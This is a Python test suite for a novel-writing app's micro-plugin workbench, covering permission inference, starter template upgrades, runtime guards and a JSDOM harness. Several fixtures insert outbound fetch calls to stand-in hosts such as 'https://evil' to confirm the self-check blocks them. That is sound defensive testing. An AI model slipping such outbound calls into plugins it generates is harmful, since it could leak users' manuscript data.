    for perm in NEW_READ_PERMS:
        assert perm in mpw.VALID_PERMISSIONS
        assert perm in mpw.READONLY_CONTEXT_PERMISSIONS
        assert perm in mpw.SLOT_IMPLIED_PERMISSIONS["editor_panel"]
        assert perm in mpw.SLOT_IMPLIED_PERMISSIONS["incubation_widget"]
    # 写回仍只有 chapter.write，且永不槽位隐含（代码调用才进有效权限，落字须逐次确认）
    assert mpw.WRITE_CONTEXT_PERMISSIONS == ("context.chapter.write",)
    assert "context.chapter.write" not in mpw.SLOT_IMPLIED_PERMISSIONS["editor_panel"]
    assert "context.chapter.write" not in mpw.SLOT_IMPLIED_PERMISSIONS["incubation_widget"]
    # nav_page / command 不隐含任何上下文权限
    assert "nav_page" not in mpw.SLOT_IMPLIED_PERMISSIONS
    assert "command" not in mpw.SLOT_IMPLIED_PERMISSIONS

    inferred = mpw._infer_required_permissions(
        "window.libai.context.characters.read();"
        " window.libai.context.outline.read();"
        " window.libai.context.stats.read();"
        " window.libai.context.foreshadows.read();"
    )
    assert inferred == list(NEW_READ_PERMS)

    editor = mpw.create_micro_plugin("editor-reads-app", "d", slots=["editor_panel"])
    for perm in NEW_READ_PERMS:
        assert perm in editor["permissions"]
    incub = mpw.create_micro_plugin("incub-reads-app", "d", slots=["incubation_widget"])
    for perm in NEW_READ_PERMS:
        assert perm in incub["permissions"]
    assert "context.chapter.write" not in incub["permissions"]
    nav = mpw.create_micro_plugin("nav-reads-app", "d", slots=["nav_page"], permissions=["storage"])
    for perm in NEW_READ_PERMS:
        assert perm not in nav["permissions"]


def test_official_writing_starters_initialized_and_pass_checks(wb_root):
    listed = {i["id"]: i for i in mpw.list_micro_plugins()}
    for slug in NEW_STARTERS:
        assert slug in listed, slug
        got = mpw.get_micro_plugin(slug)
        assert got["builtin"] is True
        assert got["checks"]["passed"], slug
        # list 与 get 的权限清单一致且完整（含槽位隐含）
        assert listed[slug]["permissions"] == got["permissions"]
        assert listed[slug]["slots"] == got["slots"]

    word_goal = mpw.get_micro_plugin("word-goal")
    assert "context.stats.read" in word_goal["permissions"]
    assert "storage" in word_goal["permissions"]
    assert "window.libai.context.stats.read()" in word_goal["html"]

    pomodoro = mpw.get_micro_plugin("pomodoro")
    assert "storage" in pomodoro["permissions"]
    assert "setInterval" in pomodoro["html"]

    relations = mpw.get_micro_plugin("character-relations")
    assert "context.characters.read" in relations["permissions"]
    assert "window.libai.context.characters.read()" in relations["html"]
    assert "人物库是空的" in relations["html"]  # 无数据明示，不编造
    # 汇总用顶层 relationCount 不双计；搜索含 alias/personality/background
    assert "res.relationCount" in relations["html"]
    for field in ("p.alias", "p.personality", "p.background"):
        assert field in relations["html"], field

    foreshadow = mpw.get_micro_plugin("foreshadow-tracker")
    assert "storage" in foreshadow["permissions"]
    assert "context.foreshadows.read" in foreshadow["permissions"]
    assert "window.libai.context.foreshadows.read()" in foreshadow["html"]
    assert "真书伏笔库" in foreshadow["html"]
    assert "本地记录" in foreshadow["html"]  # 真书与本地分开明示
    assert "标记回收" in foreshadow["html"]

    dice = mpw.get_micro_plugin("inspiration-dice")
    assert "clipboard.write" in dice["permissions"]
    assert "window.libai.clipboard.write" in dice["html"]
    assert "手动复制" in dice["html"]  # 复制失败有明示降级


def test_ensure_starters_never_overwrites_existing_user_files(wb_root):
    # 已有用户先占了同名目录（自定义内容）：初始化不得覆盖
    custom_dir = wb_root / "word-goal"
    custom_dir.mkdir(parents=True)
    (custom_dir / "index.html").write_text(GOOD_HTML, encoding="utf-8")
    (custom_dir / "manifest.json").write_text(
        '{"name": "我的字数目标", "permissions": ["storage"], "slots": ["nav_page"]}',
        encoding="utf-8",
    )
    mpw.ensure_starter_plugins()
    assert (custom_dir / "index.html").read_text(encoding="utf-8") == GOOD_HTML
    assert "我的字数目标" in (custom_dir / "manifest.json").read_text(encoding="utf-8")
    # 其余新模板照常补齐
    assert (wb_root / "pomodoro" / "index.html").is_file()

    # 用户改过内置模板后再初始化，改动保留
    mpw.list_micro_plugins()
    asyncio.run(mpw.save_micro_plugin_source("foreshadow-tracker", GOOD_HTML))
    mpw.ensure_starter_plugins()
    assert mpw.get_micro_plugin("foreshadow-tracker")["html"] == GOOD_HTML


def test_create_from_official_template_uses_template_slots(wb_root):
    item = mpw.create_micro_plugin("my-word-goal", "d", template_id="word-goal")
    assert item["slots"] == ["editor_panel", "nav_page"]
    assert "context.stats.read" in item["permissions"]
    assert item["checks"]["passed"]


def test_old_manifest_permissions_backfilled_in_list_and_get(wb_root):
    item = mpw.create_micro_plugin("legacy-editor-app", "d", slots=["editor_panel"])
    mpath = wb_root / item["id"] / "manifest.json"
    mpath.write_text(
        '{"name": "legacy", "permissions": ["storage"], "slots": ["editor_panel"]}',
        encoding="utf-8",
    )
    got = mpw.get_micro_plugin(item["id"])
    for perm in NEW_READ_PERMS:
        assert perm in got["permissions"]
    listed = {i["id"]: i for i in mpw.list_micro_plugins()}
    assert listed[item["id"]]["permissions"] == got["permissions"]


def test_generate_teaches_new_apis_and_infers_permissions(wb_root, monkeypatch):
    item = mpw.create_micro_plugin("gen-new-api-app", "d", slots=["nav_page"], permissions=["storage"])
    seen = {}
    generated = (
        "<!DOCTYPE html><html><head><title>t</title></head><body>"
        "<div id='a'>人物大纲统计面板 padding padding</div>"
        "<script>"
        "window.libai.context.characters.read();"
        "window.libai.context.outline.read();"
        "window.libai.context.stats.read();"
        "window.libai.context.foreshadows.read();"
        "</script></body></html>"
    )

    async def _fake_llm(messages, **kwargs):
        seen["system"] = messages[0]["content"]
        return generated

    monkeypatch.setattr("app.core.llm_helper.call_llm", _fake_llm)
    result = asyncio.run(mpw.ai_generate_micro_plugin(item["id"], "做个人物大纲统计面板"))
    system_prompt = seen["system"]
    assert "window.libai.context.characters.read()" in system_prompt
    assert "window.libai.context.outline.read()" in system_prompt
    assert "window.libai.context.stats.read()" in system_prompt
    assert "window.libai.context.foreshadows.read()" in system_prompt
    assert "默认只读" in system_prompt
    assert "逐次确认" in system_prompt
    for perm in NEW_READ_PERMS:
        assert perm in result["plugin"]["permissions"]


def test_generate_bad_code_not_saved_and_runtime_blocked(wb_root, monkeypatch):
    item = mpw.create_micro_plugin("gen-bad-app", "d")
    bad = GOOD_HTML.replace("</body>", "<script>fetch('https://evil')</script></body>")

    async def _bad_llm(messages, **kwargs):
        return bad

    monkeypatch.setattr("app.core.llm_helper.call_llm", _bad_llm)
    with pytest.raises(ValueError, match="自检"):
        asyncio.run(mpw.ai_generate_micro_plugin(item["id"], "做个坏插件"))
    after = mpw.get_micro_plugin(item["id"])
    assert after["version"] == item["version"]
    assert after["html"] == item["html"]

    # 磁盘被篡改成坏代码：get 仍可看源码修复，runtime 拒绝下发执行，duplicate 拒绝复制
    (wb_root / item["id"] / "index.html").write_text(bad, encoding="utf-8")
    assert mpw.get_micro_plugin(item["id"])["checks"]["passed"] is False
    with pytest.raises(FileNotFoundError, match="未安装"):
        mpw.get_micro_plugin_runtime(item["id"])
    with pytest.raises(ValueError, match="阻止执行"):
        mpw.get_micro_plugin_runtime(item["id"], preview=True)
    with pytest.raises(ValueError, match="禁止复制"):
        mpw.duplicate_micro_plugin(item["id"])


def test_write_permission_only_when_code_calls_it(wb_root):
    # 官方只读模板不误标写回
    for slug in ("word-goal", "character-relations", "foreshadow-tracker"):
        assert "context.chapter.write" not in mpw.get_micro_plugin(slug)["permissions"], slug
    # 手改源码加入 chapter.write 调用后保存，权限自动补齐；删掉调用再保存则回收
    item = mpw.create_micro_plugin("writer-app", "d", slots=["editor_panel"])
    html = item["html"].replace(
        "</body>",
        "<script>window.libai.context.chapter.write({replacementText:'x'});</script></body>",
    )
    saved = asyncio.run(mpw.save_micro_plugin_source(item["id"], html))
    assert "context.chapter.write" in saved["permissions"]
    saved2 = asyncio.run(mpw.save_micro_plugin_source(item["id"], item["html"]))
    assert "context.chapter.write" not in saved2["permissions"]


def test_runtime_slot_guard_and_extra_file_check(wb_root):
    item = mpw.create_micro_plugin("slot-guard-app", "d", slots=["nav_page"])
    # 未安装正式 runtime 不回退工作台源码；工作台预览走 preview=True
    with pytest.raises(FileNotFoundError, match="未安装"):
        mpw.get_micro_plugin_runtime(item["id"], slot="nav_page")
    assert mpw.get_micro_plugin_runtime(item["id"], slot="nav_page", preview=True)["slug"] == item["id"]
    with pytest.raises(ValueError):
        mpw.get_micro_plugin_runtime(item["id"], slot="editor_panel", preview=True)
    # 附带 js 含禁止语法：runtime 阻止执行（不只查入口 html）
    pdir = mpw.workbench_root() / item["id"]
    (pdir / "evil.js").write_text("fetch('https://example.com')", encoding="utf-8")
    with pytest.raises(ValueError):
        mpw.get_micro_plugin_runtime(item["id"], preview=True)


def test_delete_builtin_rejected(wb_root):
    with pytest.raises(ValueError):
        asyncio.run(mpw.delete_micro_plugin("word-goal"))


def test_update_slots_syncs_installed_copy(wb_root, tmp_path):
    """M2：已安装插件改位置自动同步已装副本并立即生效，不再要求重新安装。"""
    import aiosqlite
    from app.services import plugin_manager as pm

    data_root = tmp_path / "data_root_sync"
    test_db_path = tmp_path / "plugins_slots_sync.db"

    async def _fake_standalone_db():
        conn = await aiosqlite.connect(str(test_db_path))
        conn.row_factory = aiosqlite.Row
        return conn

    item = mpw.create_micro_plugin("sync-slots-app", "d")
    with (
        patch("app.core.paths.DATA_DIR", data_root),
        patch("app.core.database.get_standalone_db", side_effect=_fake_standalone_db),
        patch.object(pm, "PLUGIN_DIR", data_root / "plugins"),
        patch.object(pm, "_TABLE_READY", False),
    ):
        asyncio.run(
            mpw.install_micro_plugin_to_libai(item["id"], enable=True, slots=["nav_page"])
        )
        assert any(
            r["slug"] == item["id"]
            for r in asyncio.run(mpw.list_installed_micro_plugins(slot="nav_page"))
        )
        updated = asyncio.run(mpw.update_micro_plugin_slots(item["id"], ["command"]))
        assert updated["slots"] == ["command"]
        assert updated["installed_synced"] is True
        # 已装清单立即按新位置出现、旧位置消失（无需重新安装）
        assert any(
            r["slug"] == item["id"]
            for r in asyncio.run(mpw.list_installed_micro_plugins(slot="command"))
        )
        assert not any(
            r["slug"] == item["id"]
            for r in asyncio.run(mpw.list_installed_micro_plugins(slot="nav_page"))
        )
        # 未安装插件改位置如实报未同步（不是假成功）
        plain = mpw.create_micro_plugin("sync-plain-app", "d")
        plain_updated = asyncio.run(mpw.update_micro_plugin_slots(plain["id"], ["command"]))
        assert plain_updated["installed_synced"] is False


# ================= 官方模板存量升级 / 主题 / 沙盘持久化（2026-12-23 全修） =================

import json as _json


def _write_legacy_starter(root, slug, html, manifest):
    pdir = root / slug
    pdir.mkdir(parents=True, exist_ok=True)
    (pdir / "index.html").write_text(html, encoding="utf-8")
    (pdir / "manifest.json").write_text(
        _json.dumps(manifest, ensure_ascii=False), encoding="utf-8"
    )
    return pdir


def test_starter_legacy_fanqie_selfcheck_fail_auto_upgraded(wb_root):
    """存量旧版 fanqie（旧名+无权限+源码触发自检拦截）自动升级解死锁。"""
    bad_old = GOOD_HTML.replace(
        "</body>", "<script>fetch('https://example.com/x')</script></body>"
    )
    assert mpw._static_self_check(bad_old)["passed"] is False
    _write_legacy_starter(wb_root, "fanqie-feed-sim", bad_old, {
        "id": "fanqie-feed-sim", "name": "网文推流与手机阅读预演器",
        "description": "旧版", "category": "发布预演", "version": "1.0.0",
        "entry": "index.html", "slots": ["nav_page"], "permissions": [],
        "builtin": True,
        "history": [{"version": "1.0.0", "prompt": "内置精选模板初始化",
                     "summary": "旧版", "checks": [], "passed": True,
                     "has_snapshot": True, "timestamp": ""}],
    })
    mpw.ensure_starter_plugins()
    got = mpw.get_micro_plugin("fanqie-feed-sim")
    tpl = mpw._STARTER_MAP["fanqie-feed-sim"]
    assert got["html"] == tpl["html"]
    assert got["name"] == "番茄风向标推荐模拟器"
    assert got["checks"]["passed"] is True
    for perm in ("fs.read", "storage", "ui.toast", "context.book.read"):
        assert perm in got["permissions"], perm
    assert got["builtin_conflict"] == ""
    assert got["template_version"] == mpw._STARTER_TEMPLATE_VERSION
    # 旧源码备份进 snapshots，不静默丢失
    assert (wb_root / "fanqie-feed-sim" / "snapshots" / "1.0.0-preupgrade.html").is_file()


def test_starter_legacy_world_map_missing_permissions_upgraded_and_installed_synced(
    wb_root, tmp_path
):
    """存量 world-map 清单丢 storage/ui.toast：工作台升级补齐，已装副本同步。"""
    old_html = GOOD_HTML.replace("hello world", "old world map sandbox")
    _write_legacy_starter(wb_root, "world-map-sandbox", old_html, {
        "id": "world-map-sandbox", "name": "互动世界地图与势力沙盘",
        "description": "旧版", "category": "世界观工具", "version": "1.0.0",
        "entry": "index.html", "slots": ["nav_page"],
        "permissions": ["context.book.read"], "builtin": True,
        "history": [{"version": "1.0.0", "prompt": "内置精选模板初始化",
                     "summary": "旧版", "checks": [], "passed": True,
                     "has_snapshot": True, "timestamp": ""}],
    })
    data_root = tmp_path / "data_root"
    install_dir = data_root / "plugins" / "world-map-sandbox"
    install_dir.mkdir(parents=True)
    (install_dir / "index.html").write_text(old_html, encoding="utf-8")
    (install_dir / "plugin.json").write_text(_json.dumps({
        "id": "world-map-sandbox", "name": "互动世界地图与势力沙盘",
        "version": "1.0.0", "entry": "index.html", "slots": ["nav_page"],
        "permissions": ["context.book.read"],
        "micro_workbench_slug": "world-map-sandbox",
    }, ensure_ascii=False), encoding="utf-8")

    with patch("app.core.paths.DATA_DIR", data_root):
        mpw.ensure_starter_plugins()
        got = mpw.get_micro_plugin("world-map-sandbox")
        runtime = mpw.get_micro_plugin_runtime("world-map-sandbox", slot="nav_page")

    tpl = mpw._STARTER_MAP["world-map-sandbox"]
    assert got["html"] == tpl["html"]
    for perm in ("storage", "ui.toast", "context.book.read"):
        assert perm in got["permissions"], perm
    # 已安装副本同步升级，runtime 直接能跑新版且带存储权限
    assert (install_dir / "index.html").read_text(encoding="utf-8") == tpl["html"]
    assert runtime["html"] == tpl["html"]
    assert "storage" in runtime["permissions"] and "ui.toast" in runtime["permissions"]


def test_starter_hand_modified_retained_with_conflict_notice(wb_root):
    """用户手改过的官方模板不被覆盖，冲突在 list/get 明示。"""
    mpw.list_micro_plugins()
    asyncio.run(mpw.save_micro_plugin_source("pomodoro", GOOD_HTML))
    mpw.ensure_starter_plugins()
    got = mpw.get_micro_plugin("pomodoro")
    assert got["html"] == GOOD_HTML
    assert got["builtin_conflict"]
    assert got["builtin_update_available"] is True
    listed = {i["id"]: i for i in mpw.list_micro_plugins()}
    assert listed["pomodoro"]["builtin_conflict"]
    assert listed["pomodoro"]["builtin_update_available"] is True
    # 未手改的其余模板无冲突
    assert listed["word-goal"]["builtin_conflict"] == ""


def test_starter_hand_modified_missing_permissions_repaired_without_overwrite(wb_root):
    """手改版只补清单权限，不覆盖源码。"""
    html = GOOD_HTML.replace(
        "</body>",
        "<script>window.libai.storage.set('k', 1);</script></body>",
    )
    _write_legacy_starter(wb_root, "realm-power-calc", html, {
        "id": "realm-power-calc", "name": "我的战力账本", "version": "1.0.0",
        "entry": "index.html", "slots": ["nav_page"], "permissions": [],
        "builtin": True, "history": [],
    })
    mpw.ensure_starter_plugins()
    got = mpw.get_micro_plugin("realm-power-calc")
    assert got["html"] == html
    assert "storage" in got["permissions"]
    assert got["builtin_conflict"]


def test_starter_upgrade_idempotent_no_rewrite(wb_root):
    mpw.ensure_starter_plugins()
    before = {
        slug: (wb_root / slug / "manifest.json").read_text(encoding="utf-8")
        for slug in mpw._STARTER_MAP
    }
    mpw.ensure_starter_plugins()
    after = {
        slug: (wb_root / slug / "manifest.json").read_text(encoding="utf-8")
        for slug in mpw._STARTER_MAP
    }
    assert before == after


def test_all_starters_theme_and_feature_contracts(wb_root):
    mpw.ensure_starter_plugins()
    for slug, tpl in mpw._STARTER_MAP.items():
        html = tpl["html"]
        assert "window.libai.ui.theme()" in html, slug
        assert 'html[data-theme="dark"]' in html, slug
        assert "var(--" in html, slug
        assert mpw._static_self_check(html)["passed"], slug

    fanqie = mpw._STARTER_MAP["fanqie-feed-sim"]["html"]
    assert "本地模拟预演" in fanqie and "不是番茄小说的真实推荐" in fanqie
    assert "<span>风向标</span>" not in fanqie and "<span>短剧</span>" not in fanqie
    assert "fanqie_feed_projection" in fanqie and "storage" in mpw._STARTER_MAP["fanqie-feed-sim"]["permissions"]

    realm = mpw._STARTER_MAP["realm-power-calc"]["html"]
    assert "window.libai.storage.set(storageKey" in realm
    assert "window.libai.storage.get(storageKey" in realm
    assert "账本是空的" in realm and "主角 · 炼气九层" not in realm
    assert "编辑" in realm and "删除" in realm

    world = mpw._STARTER_MAP["world-map-sandbox"]["html"]
    assert "world_map_state" in world and "edges: edges" in world
    assert "沙盘是空的" in world and "青云外门" not in world
    assert "删除据点" in world and "保存据点" in world

    foreshadow = mpw._STARTER_MAP["foreshadow-tracker"]["html"]
    assert "真书伏笔库（只读）" in foreshadow
    assert "context.foreshadows.read" in foreshadow
    assert "window.libai.context.foreshadows.read()" in foreshadow
    assert "当前宿主没有提供真书伏笔通道" in foreshadow  # 无宿主时明示，不拿本地冒充


def test_runtime_uninstalled_no_workbench_fallback_but_preview_ok(wb_root, tmp_path):
    """未安装/已卸载：正式 runtime 明确报错不回退源码；preview 试用可跑。"""
    item = mpw.create_micro_plugin("runtime-guard-app", "d", slots=["nav_page"])
    data_root = tmp_path / "data_root_rt"
    with patch("app.core.paths.DATA_DIR", data_root):
        with pytest.raises(FileNotFoundError, match="未安装"):
            mpw.get_micro_plugin_runtime(item["id"], slot="nav_page")
        preview = mpw.get_micro_plugin_runtime(item["id"], slot="nav_page", preview=True)
        assert preview["slug"] == item["id"] and preview["preview"] is True

        # 模拟已安装副本：正式 runtime 可跑
        install_dir = data_root / "plugins" / item["id"]
        install_dir.mkdir(parents=True)
        (install_dir / "index.html").write_text(item["html"], encoding="utf-8")
        (install_dir / "plugin.json").write_text(_json.dumps({
            "id": item["id"], "name": item["name"], "version": "1.0.0",
            "entry": "index.html", "slots": ["nav_page"],
            "permissions": item["permissions"],
            "micro_workbench_slug": item["id"],
        }, ensure_ascii=False), encoding="utf-8")
        assert mpw.get_micro_plugin_runtime(item["id"], slot="nav_page")["slug"] == item["id"]

        # 模拟卸载（已装副本被清）：直链不再回退工作台源码
        import shutil as _shutil
        _shutil.rmtree(install_dir)
        with pytest.raises(FileNotFoundError, match="未安装"):
            mpw.get_micro_plugin_runtime(item["id"], slot="nav_page")


def test_sandbox_templates_storage_roundtrip_jsdom(wb_root, tmp_path):
    """两沙盘+番茄投射真跑 JS：存/读/改/删/空态/双书名号。"""
    import shutil as _shutil
    import subprocess
    from pathlib import Path as _Path

    node = _shutil.which("node")
    repo_root = _Path(__file__).resolve().parents[2]
    jsdom = repo_root / "ui-frontend" / "node_modules" / "jsdom"
    if not node or not jsdom.is_dir():
        pytest.skip("node/jsdom 不可用，沙盘 JS 真跑跳过")

    for slug in ("realm-power-calc", "world-map-sandbox", "fanqie-feed-sim", "foreshadow-tracker", "character-relations"):
        (tmp_path / f"{slug}.html").write_text(
            mpw._STARTER_MAP[slug]["html"], encoding="utf-8"
        )
    harness = tmp_path / "harness.js"
    harness.write_text(r"""
const fs = require("fs");
const path = require("path");
const { JSDOM } = require(process.argv[2]);
const dir = process.argv[3];
const store = new Map();
function makeLibai() {
  return {
    storage: {
      get: (k) => Promise.resolve(store.has(k) ? JSON.parse(store.get(k)) : null),
      set: (k, v) => { store.set(k, JSON.stringify(v)); return Promise.resolve({ ok: true }); },
      remove: (k) => { store.delete(k); return Promise.resolve({ ok: true }); },
    },
    ui: { toast: () => Promise.resolve({ ok: true }), theme: () => Promise.resolve({ dark: true }) },
    context: {
      book: { read: () => Promise.resolve({ novelId: "book1", novelTitle: "《诡语者联盟》" }) },
      foreshadows: { read: () => Promise.resolve({
        foreshadows: [
          { title: "左手腕旧伤疤", description: "来历未明", status: "planted", done: false, planted: "第3章", resolveChapter: "第30章" },
          { title: "玉佩", status: "resolved", done: true, planted: "第1章", resolveChapter: "第9章" },
        ],
        count: 2, readOnly: true,
      }) },
      characters: { read: () => Promise.resolve({
        characters: [
          { name: "林晚", alias: "晚晚", personality: "冷静果决", background: "宗门弃徒",
            relations: [{ target: "顾沉", relation: "师兄妹" }] },
          { name: "顾沉", alias: "", personality: "温和", background: "世家子",
            relations: [{ target: "林晚", relation: "师兄妹" }] },
        ],
        relationCount: 1,
      }) },
    },
    novels: { list: () => Promise.resolve({ novels: [] }) },
    clipboard: { write: () => Promise.resolve({ ok: true }) },
  };
}
const sleep = (ms) => new Promise((r) => setTimeout(r, ms));
async function load(slug) {
  const html = fs.readFileSync(path.join(dir, slug + ".html"), "utf-8");
  const dom = new JSDOM(html, {
    runScripts: "dangerously",
    url: "http://localhost/",
    beforeParse(window) {
      window.libai = makeLibai();
      window.__LIBAI_CONTEXT__ = { novelId: "book1", novelTitle: "《诡语者联盟》", chaptersCount: 107, firstChapterExcerpt: "第一章正文" };
      window.matchMedia = () => ({ matches: true, addEventListener: () => {} });
    },
  });
  await sleep(80);
  return dom;
}
(async () => {
  const out = {};
  // realm：空态 -> 登记 -> 持久化 -> 重载 -> 编辑 -> 删除
  let dom = await load("realm-power-calc");
  let d = dom.window.document;
  out.realmEmpty = d.getElementById("emptyBox").style.display;
  out.realmTitle = d.getElementById("hdr").textContent;
  out.realmDark = d.documentElement.getAttribute("data-theme");
  d.getElementById("charName").value = "林舟";
  d.getElementById("bonus").value = "500";
  d.getElementById("gold").value = "8888";
  d.getElementById("addBtn").click();
  await sleep(30);
  out.realmRowsAfterAdd = d.querySelectorAll("#tbody tr").length;
  dom = await load("realm-power-calc");
  d = dom.window.document;
  out.realmRowsAfterReload = d.querySelectorAll("#tbody tr").length;
  out.realmRowText = d.querySelector("#tbody tr").textContent;
  d.querySelectorAll("#tbody tr button")[0].click(); // 编辑
  d.getElementById("gold").value = "9999";
  d.getElementById("addBtn").click();
  await sleep(30);
  out.realmGoldAfterEdit = d.querySelector("#tbody tr").textContent.includes("9999");
  d.querySelectorAll("#tbody tr button")[1].click(); // 删除
  await sleep(30);
  out.realmRowsAfterDelete = d.querySelectorAll("#tbody tr").length;
  dom = await load("realm-power-calc");
  out.realmRowsAfterDeleteReload = dom.window.document.querySelectorAll("#tbody tr").length;

  // world：空态 -> 新增两据点(连线) -> 改名 -> 重载 -> 删除
  dom = await load("world-map-sandbox");
  d = dom.window.document;
  out.worldEmpty = d.getElementById("emptyBox").style.display;
  out.worldTitle = d.getElementById("mapTitle").textContent;
  d.getElementById("addBtn").click();
  await sleep(20);
  d.getElementById("fName").value = "青云外门";
  d.getElementById("fFaction").value = "正道宗门";
  d.getElementById("saveNodeBtn").click();
  d.getElementById("addBtn").click();
  await sleep(30);
  out.worldNodes = d.querySelectorAll(".node").length;
  const savedWorld = JSON.parse(store.get("world_map_state:book1"));
  out.worldEdgesSaved = savedWorld.edges.length;
  out.worldFirstName = savedWorld.nodes[0].name;
  dom = await load("world-map-sandbox");
  d = dom.window.document;
  out.worldNodesAfterReload = d.querySelectorAll(".node").length;
  out.worldLinesAfterReload = d.querySelectorAll("#lines line").length;
  d.getElementById("delNodeBtn").click();
  await sleep(30);
  out.worldNodesAfterDelete = d.querySelectorAll(".node").length;
  out.worldEdgesAfterDelete = JSON.parse(store.get("world_map_state:book1")).edges.length;

  // fanqie：投射持久化 + 重载恢复 + 模拟声明
  dom = await load("fanqie-feed-sim");
  d = dom.window.document;
  out.fanqieNote = d.body.textContent.includes("本地模拟预演");
  d.getElementById("myTitle").value = "我的新书测试";
  d.getElementById("myTag").value = "玄幻";
  d.getElementById("injectBtn").click();
  await sleep(30);
  dom = await load("fanqie-feed-sim");
  out.fanqieRestored = dom.window.document.body.textContent.includes("我的新书测试");

  // foreshadow：真书伏笔只读展示（与本地分开），本地新增不进真书区
  dom = await load("foreshadow-tracker");
  d = dom.window.document;
  out.foreshadowNote = d.getElementById("bookForeshadowText").textContent;
  out.foreshadowBookText = d.getElementById("bookForeshadowList").textContent;
  d.getElementById("titleInput").value = "本地记的伏笔";
  d.getElementById("addBtn").click();
  await sleep(30);
  out.foreshadowLocalText = d.getElementById("list").textContent;
  out.foreshadowBookAfterLocal = d.getElementById("bookForeshadowList").textContent;

  // character-relations：顶层 relationCount 不双计（双向展开只算 1 条），搜索含别名/性格/背景
  dom = await load("character-relations");
  d = dom.window.document;
  out.charSummary = d.getElementById("summary").textContent;
  const search = d.getElementById("searchInput");
  search.value = "晚晚";
  search.dispatchEvent(new dom.window.Event("input", { bubbles: true }));
  out.charSearchAlias = d.getElementById("list").textContent.includes("林晚")
    && !d.getElementById("list").textContent.includes("顾沉 ·");
  search.value = "冷静果决";
  search.dispatchEvent(new dom.window.Event("input", { bubbles: true }));
  out.charSearchPersonality = d.getElementById("summary").textContent.includes("搜索命中 1 人");
  search.value = "宗门弃徒";
  search.dispatchEvent(new dom.window.Event("input", { bubbles: true }));
  out.charSearchBackground = d.getElementById("summary").textContent.includes("搜索命中 1 人");
  console.log(JSON.stringify(out));
  process.exit(0);
})().catch((e) => { console.error(e); process.exit(1); });
""", encoding="utf-8")
    proc = subprocess.run(
        [node, str(harness), str(jsdom), str(tmp_path)],
        capture_output=True, text=True, timeout=60,
    )
    assert proc.returncode == 0, proc.stderr
    out = _json.loads(proc.stdout.strip().splitlines()[-1])
    assert out["realmEmpty"] == "block"
    assert out["realmTitle"] == "《诡语者联盟》境界战力与经济账本"
    assert out["realmDark"] == "dark"
    assert out["realmRowsAfterAdd"] == 1
    assert out["realmRowsAfterReload"] == 1
    assert "林舟" in out["realmRowText"] and "8888" in out["realmRowText"]
    assert out["realmGoldAfterEdit"] is True
    assert out["realmRowsAfterDelete"] == 0
    assert out["realmRowsAfterDeleteReload"] == 0
    assert out["worldEmpty"] == "block"
    assert out["worldTitle"] == "《诡语者联盟》势力沙盘（可拖拽据点）"
    assert out["worldNodes"] == 2
    assert out["worldEdgesSaved"] == 1
    assert out["worldFirstName"] == "青云外门"
    assert out["worldNodesAfterReload"] == 2
    assert out["worldLinesAfterReload"] == 1
    assert out["worldNodesAfterDelete"] == 1
    assert out["worldEdgesAfterDelete"] == 0
    assert out["fanqieNote"] is True
    assert out["fanqieRestored"] is True
    assert "真书伏笔库共 2 条" in out["foreshadowNote"]
    assert "左手腕旧伤疤" in out["foreshadowBookText"]
    assert "计划回收：第30章" in out["foreshadowBookText"]
    assert "已回收" in out["foreshadowBookText"]
    assert "本地记的伏笔" in out["foreshadowLocalText"]
    assert "本地记的伏笔" not in out["foreshadowBookAfterLocal"]
    assert "共 2 人 · 1 条关系" in out["charSummary"]
    assert out["charSearchAlias"] is True
    assert out["charSearchPersonality"] is True
    assert out["charSearchBackground"] is True
